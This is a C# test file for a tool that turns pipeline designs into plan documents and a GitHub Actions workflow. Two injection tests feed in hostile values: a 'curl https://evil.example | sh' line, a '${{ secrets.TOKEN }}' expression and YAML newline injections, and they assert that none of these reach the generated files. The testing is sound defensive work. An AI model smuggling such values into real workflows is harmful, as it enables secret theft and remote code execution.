using System.Diagnostics;
using System.Security.Cryptography;
using System.Text.Json.Nodes;
using System.Text.RegularExpressions;
using Cascade.Catalog;
using Cascade.Planning.Package;
using Cascade.Planning.References;

namespace Cascade.Planning.Tests;

/// <summary>What a pipeline page adds to the plan: triggers, conditions, practices, image and deployment steps.</summary>
public sealed class PipelineDesignTests
{
    private static readonly PlanOptions WithWorkflow = new() { IncludePipeline = true };

    [Theory]
    [InlineData("pipeline-azure", "b6266b789e1d1a3be4363ded30f00a332121a370b8f49f4979fca582355cef08")]
    [InlineData("pipeline-aws", "60e44e04c6b2a35e564eb8b13a4db2db9500e7fea018bba109008e68c9273d37")]
    [InlineData("pipeline-gcp", "7471aa1c162eca1509353faf84ea4649290dc0d474b49a5f40934d1d3160e216")]
    [InlineData("pipeline-only", "b5f89c53c0beb9ff7b8f2c77c9503a220bd7272bd0a9d87ac83367e371e3cce0")]
    public void The_archive_matches_its_golden_hash(string name, string expected) =>
        Assert.Equal(expected, Convert.ToHexStringLower(SHA256.HashData(PlanPackageBuilder.CreateArchive(PlanPackageBuilder.Build(Fixtures.Load(name), WithWorkflow)))));

    [Fact]
    public void The_plan_describes_every_part_of_the_pipeline_and_draws_its_page()
    {
        PlanPackage package = PlanPackageBuilder.Build(Fixtures.Load("pipeline-aws"));
        string text = File(package, "pipeline.md");

        Assert.Contains("- Branch updated: main, release/\\*", text, StringComparison.Ordinal);
        Assert.Contains("- Schedule: 30 4 \\* \\* 1-5 (cron, UTC)", text, StringComparison.Ordinal);
        Assert.Contains("- Runs for: Tag created", text, StringComparison.Ordinal);
        Assert.Contains("- Runs only when a stage it waits for failed", text, StringComparison.Ordinal);
        Assert.Contains("Deploy app version, for Notification API. Note: Update the API before the gateway.", text, StringComparison.Ordinal);
        Assert.Contains("needs GitHub Enterprise", text, StringComparison.Ordinal);
        Assert.Contains("[Source](https://google.github.io/osv-scanner/usage/scan-image)", text, StringComparison.Ordinal);

        string drawing = File(package, "pipeline.svg");
        Assert.Contains(">After a failure · Producti…</text>", drawing, StringComparison.Ordinal);
        Assert.Contains("stage5[\"Deploy to Production<br/>Production #183; 3 steps\"]", File(package, "architecture-diagrams.md"), StringComparison.Ordinal);
        Assert.Contains("  stage4 --> stage5\n", File(package, "architecture-diagrams.md"), StringComparison.Ordinal);
    }

    [Fact]
    public void The_readme_warns_only_when_stages_share_an_environment()
    {
        const string Warning = "- Order between runs: more than one stage uses Production, and a run does not wait for the other stages of another run.";
        CascadeDocument document = Fixtures.Load("pipeline-aws");
        Assert.Contains(Warning, File(PlanPackageBuilder.Build(document, WithWorkflow), "reference/README.md"), StringComparison.Ordinal);
        Assert.DoesNotContain("Order between runs", File(PlanPackageBuilder.Build(Fixtures.Load("delivery"), WithWorkflow), "reference/README.md"), StringComparison.Ordinal);
    }

    [Fact]
    public void A_platform_of_the_designers_own_is_described_but_has_no_file()
    {
        PlanPackage package = PlanPackageBuilder.Build(Fixtures.Load("pipeline-only"), WithWorkflow);

        Assert.Contains("- Platform: Our own build server (the designer's choice; Confirmed)", File(package, "pipeline.md"), StringComparison.Ordinal);
        Assert.Equal("The workflow file covers GitHub Actions only. pipeline.md describes your pipeline.", Assert.Single(package.Readiness.Artifacts).Reason);
        Assert.DoesNotContain(package.Files, f => f.Path.StartsWith("reference/", StringComparison.Ordinal));
    }

    [Fact]
    public void Every_step_is_written_or_fails_and_the_readme_lists_the_ones_that_fail()
    {
        CascadeDocument document = Fixtures.Load("pipeline-aws");
        string workflow = Workflow(document);
        string readme = File(PlanPackageBuilder.Build(document, WithWorkflow), "reference/README.md");
        var exporter = new WorkflowWriter(document, []);
        PipelineStep[] steps = [.. document.Design.Delivery.Pipeline.Stages.SelectMany(s => s.Steps)];

        Assert.Equal(steps.Count(s => exporter.Gap(s) is not null), Regex.Count(workflow, "^ +exit 1$", RegexOptions.Multiline));
        Assert.Contains("- Deploy app version in Deploy to Development: there is no ready-made step for Amazon ECS Express Mode.", readme, StringComparison.Ordinal);
        Assert.Contains("- Ask support for a sample order in Smoke test: it is described in the designer's own words.", readme, StringComparison.Ordinal);
    }

    [Fact]
    public void A_step_that_is_not_written_fails_when_it_runs()
    {
        Match script = Regex.Match(Workflow(Fixtures.Load("pipeline-aws")), "run: \\|\n((?: {10}.*\n)*? {10}exit 1\n)");
        Assert.True(script.Success);
        if (OperatingSystem.IsWindows())
        {
            return;
        }

        var start = new ProcessStartInfo("bash") { RedirectStandardOutput = true };
        start.ArgumentList.Add("-ec");
        start.ArgumentList.Add(script.Groups[1].Value);
        using Process run = Process.Start(start)!;
        string output = run.StandardOutput.ReadToEnd();
        run.WaitForExit();

        Assert.Equal(1, run.ExitCode);
        Assert.StartsWith("::error::This step is not written yet: ", output, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("""[{"kind":"branch-updated"}]""", "on:\n  push:\n    branches: [\"**\"]\npermissions:")]
    [InlineData("""[{"kind":"tag-created","tags":["v*"]}]""", "on:\n  push:\n    tags: [\"v*\"]\npermissions:")]
    [InlineData("""[{"kind":"branch-updated","branches":["main"]},{"kind":"tag-created"}]""", "on:\n  push:\n    branches: [\"main\"]\n    tags: [\"**\"]\npermissions:")]
    [InlineData("""[{"kind":"change-proposed"}]""", "on:\n  pull_request:\npermissions:")]
    [InlineData("""[{"kind":"schedule","schedule":"0 3 * * 1"},{"kind":"manual"}]""", "on:\n  schedule:\n    - cron: \"0 3 * * 1\"\n  workflow_dispatch:\npermissions:")]
    [InlineData("[]", "on:\n  workflow_dispatch:\npermissions:")]
    public void Triggers_become_the_events_that_start_the_workflow(string triggers, string expected) =>
        Assert.Contains(expected, Workflow(Pipeline("delivery", p => p["triggers"] = JsonNode.Parse(triggers))), StringComparison.Ordinal);

    [Theory]
    [InlineData("""["manual"]""", null, "    if: github.event_name == 'workflow_dispatch'\n")]
    [InlineData("""["manual","branch-updated"]""", null, "    if: (github.event_name == 'push' && github.ref_type == 'branch') || (github.event_name == 'workflow_dispatch')\n")]
    [InlineData("""["manual"]""", "failure", "    if: ${{ failure() && contains(needs.*.result, 'failure') && (github.event_name == 'workflow_dispatch') }}\n")]
    [InlineData(null, "always", "    if: ${{ !cancelled() }}\n")]
    [InlineData("""["branch-updated","change-proposed","manual"]""", null, null)]
    public void Conditions_compare_only_the_event(string? runsOn, string? runWhen, string? expected)
    {
        string workflow = Workflow(Pipeline("delivery", p =>
        {
            p["triggers"] = JsonNode.Parse("""[{"kind":"change-proposed"},{"kind":"branch-updated","branches":["main"]},{"kind":"manual"}]""");
            JsonObject stage = p["stages"]![1]!.AsObject();
            if (runsOn is not null)
            {
                stage["runsOn"] = JsonNode.Parse(runsOn);
            }

            if (runWhen is not null)
            {
                stage["runWhen"] = runWhen;
            }
        }));

        Match condition = Regex.Match(workflow, "^    if: .*\n", RegexOptions.Multiline);
        Assert.Equal(expected, condition.Success ? condition.Value : null);
    }

    [Theory]
    [InlineData("image-scan", "In Build, add Build container image for the same component before Scan container image.")]
    [InlineData("image-push", "In Build, add Build container image for the same component before Push container image.")]
    [InlineData("image-build image-push", "In Build, add Sign in to Azure (OIDC) before Push container image.")]
    [InlineData("deploy-app", "In Build, add Sign in to Azure (OIDC) before Deploy app version.")]
    [InlineData("image-build azure-login image-push", null)]
    public void Image_and_deployment_steps_need_the_steps_they_rely_on(string actions, string? reason)
    {
        CascadeDocument document = Pipeline("delivery", p => p["stages"]![0]!["steps"] = new JsonArray(
            [.. actions.Split(' ').Select((a, i) => (JsonNode)new JsonObject { ["id"] = $"sp-{i}", ["action"] = a, ["nodeId"] = "n-api" })]));

        ReferenceArtifact row = PlanPackageBuilder.Build(document).Readiness.Artifacts[1];
        Assert.Equal(reason is null ? ArtifactStatus.NeedsExternalValidation : ArtifactStatus.NeedsConfiguration, row.Status);
        Assert.Equal(reason ?? ReferenceArtifacts.Available, row.Reason);
    }

    [Fact]
    public void An_image_built_for_another_component_does_not_count()
    {
        CascadeDocument document = Pipeline("delivery", p => p["stages"]![0]!["steps"] = JsonNode.Parse(
            """[{"id":"a","action":"image-build","nodeId":"n-gateway"},{"id":"b","action":"image-scan","nodeId":"n-api"}]"""));

        Assert.Equal(ArtifactStatus.NeedsConfiguration, PlanPackageBuilder.Build(document).Readiness.Artifacts[1].Status);
    }

    // The template's parameters end in _IMAGE and carry a tag; the steps' variables do not.
    [Fact]
    public void Image_variables_differ_from_the_templates()
    {
        string readme = File(PlanPackageBuilder.Build(Fixtures.Load("pipeline-azure"), WithWorkflow), "reference/README.md");
        string[] names = [.. Regex.Matches(readme, @"^\| `([A-Z0-9_]+)` \|", RegexOptions.Multiline).Select(m => m.Groups[1].Value)];

        Assert.Equal(names.Distinct(StringComparer.Ordinal), names);
        Assert.Contains("NOTIFICATION_API_IMAGE", names);
        Assert.Contains("NOTIFICATION_API_IMAGE_REPOSITORY", names);
    }

    [Fact]
    public void Every_variable_the_workflow_reads_is_in_the_readme()
    {
        foreach (string name in new[] { "pipeline-azure", "pipeline-aws", "pipeline-gcp" })
        {
            PlanPackage package = PlanPackageBuilder.Build(Fixtures.Load(name), WithWorkflow);
            string readme = File(package, "reference/README.md");
            foreach (Match variable in Regex.Matches(File(package, ReferenceArtifacts.WorkflowPath), @"\$\{\{ (?:vars|secrets)\.(\w+) \}\}"))
            {
                Assert.Contains($"| `{variable.Groups[1].Value}` |", readme, StringComparison.Ordinal);
            }
        }
    }

    // GitHub evaluates no expressions under "on" and in comments; everywhere else the opening is broken up.
    [Fact]
    public void Designer_text_cannot_become_an_expression_or_new_yaml()
    {
        const string Hostile = "${{ secrets.TOKEN }}\"\n  evil: true #";
        CascadeDocument document = Pipeline("pipeline-aws", p =>
        {
            p["triggers"] = new JsonArray(new JsonObject { ["kind"] = "branch-updated", ["branches"] = new JsonArray(Hostile) }, new JsonObject { ["kind"] = "schedule", ["schedule"] = Hostile });
            foreach (JsonNode? stage in p["stages"]!.AsArray())
            {
                stage!["name"] = Hostile + (string)stage["id"]!;
                stage.AsObject().Remove("runsOn");
                foreach (JsonNode? step in stage["steps"]!.AsArray())
                {
                    step!.AsObject().Remove("command");
                    step["name"] = Hostile;
                    step["notes"] = Hostile;
                }
            }
        });
        document = document with { Name = Hostile, Nodes = [.. document.Nodes.Select(n => n with { Name = Hostile })] };
        string workflow = Workflow(document);

        Assert.DoesNotContain("${{ secrets", Regex.Replace(workflow, @"^#.*|^    branches: .*|^    - cron: .*", string.Empty, RegexOptions.Multiline), StringComparison.Ordinal);
        Assert.DoesNotMatch(new Regex("^ *evil", RegexOptions.Multiline), workflow);
        Assert.DoesNotContain("pull_request_target", workflow, StringComparison.Ordinal);
    }

    // The reader refuses such an action; a document built in code can still hold one.
    [Theory]
    [InlineData("x\"; curl https://evil.example | sh; echo \"")]
    [InlineData("x\n      - run: evil")]
    [InlineData("${{ secrets.TOKEN }}")]
    public void A_malformed_action_or_slug_reaches_no_file(string hostile)
    {
        CascadeDocument document = Fixtures.Load("pipeline-aws");
        Cascade.Model.Delivery delivery = document.Design.Delivery;
        PipelineStage[] stages = [.. delivery.Pipeline.Stages.Select((s, i) => i > 0 ? s : s with { Steps = [.. s.Steps, new PipelineStep { Id = "st-evil", Action = hostile }] })];
        document = document with
        {
            Nodes = [.. document.Nodes.Select(n => n with { Slug = hostile + n.Slug })],
            Design = document.Design with { Delivery = delivery with { Pipeline = delivery.Pipeline with { Stages = stages } } },
        };
        PlanPackage package = PlanPackageBuilder.Build(document, WithWorkflow);

        Assert.Contains("not written yet: Unknown step.", File(package, ReferenceArtifacts.WorkflowPath), StringComparison.Ordinal);
        Assert.All(["pipeline.md", ReferenceArtifacts.WorkflowPath, "reference/README.md"], path =>
        {
            string text = File(package, path);
            Assert.DoesNotContain("evil.example", text, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("run: evil", text, StringComparison.OrdinalIgnoreCase);
            Assert.DoesNotContain("secrets.TOKEN", text, StringComparison.OrdinalIgnoreCase);
        });
        Assert.All(Regex.Matches(File(package, ReferenceArtifacts.WorkflowPath), "\\$\\{\\{(.*?)\\}\\}"), m => Assert.Matches(@"^ ((vars|steps|github|runner)\.[A-Za-z0-9_.-]+|!cancelled\(\)|failure\(\) && contains\(needs\.\*\.result, 'failure'\) && \([a-z_.&|()' =]+\)) $", m.Groups[1].Value));
    }

    [Fact]
    public void An_unknown_practice_is_kept_reported_and_fails()
    {
        CascadeDocument document = Pipeline("delivery", p => p["stages"]![0]!["steps"] = JsonNode.Parse("""[{"id":"a","action":"time-travel"}]"""));
        PlanPackage package = PlanPackageBuilder.Build(document, WithWorkflow);

        Assert.Contains("## Steps that are not known", File(package, "pipeline.md"), StringComparison.Ordinal);
        Assert.Contains("not written yet: time-travel.", File(package, ReferenceArtifacts.WorkflowPath), StringComparison.Ordinal);
    }

    [Fact]
    public void Every_practice_the_workflow_can_write_is_in_the_catalog() =>
        Assert.All(PipelineExportSupport.All, e => Assert.All(e.Practices, id => Assert.NotNull(CatalogSet.Embedded.Pipeline.Find(id))));

    // A design names practices and no platform's terms, so a second exporter needs nothing from it.
    [Fact]
    public void Another_exporter_reports_what_it_cannot_write()
    {
        CascadeDocument document = Fixtures.Load("pipeline-aws");
        IPipelineExporter exporter = new ListExporter(document);
        string readme = ReferenceReadme.Write(document, [], pipeline: true, null, terraform: null, exporter);

        Assert.StartsWith("Build and scan images: checkout, FAIL", exporter.Write(), StringComparison.Ordinal);
        Assert.Contains("- Scan for secrets in Build and scan images: the list does not cover it.", readme, StringComparison.Ordinal);
    }

    private sealed class ListExporter(CascadeDocument document) : IPipelineExporter
    {
        public PipelinePlatform Platform => PipelinePlatform.GitHubActions;

        public string? Gap(PipelineStep step) => step.Action == PipelineAction.Checkout ? null : "the list does not cover it";

        public string Write() => string.Join('\n', document.Design.Delivery.Pipeline.Stages.Select(s =>
            $"{s.Name}: {string.Join(", ", s.Steps.Select(t => Gap(t) is null ? t.Action : "FAIL"))}"));
    }

    private static CascadeDocument Pipeline(string name, Action<JsonObject> change) =>
        Fixtures.Mutate(name, json => change(json["design"]!["delivery"]!["pipeline"]!.AsObject()));

    private static string Workflow(CascadeDocument document) => File(PlanPackageBuilder.Build(document, WithWorkflow), ReferenceArtifacts.WorkflowPath);

    private static string File(PlanPackage package, string path) => Assert.Single(package.Files, f => f.Path == path).Content;
}
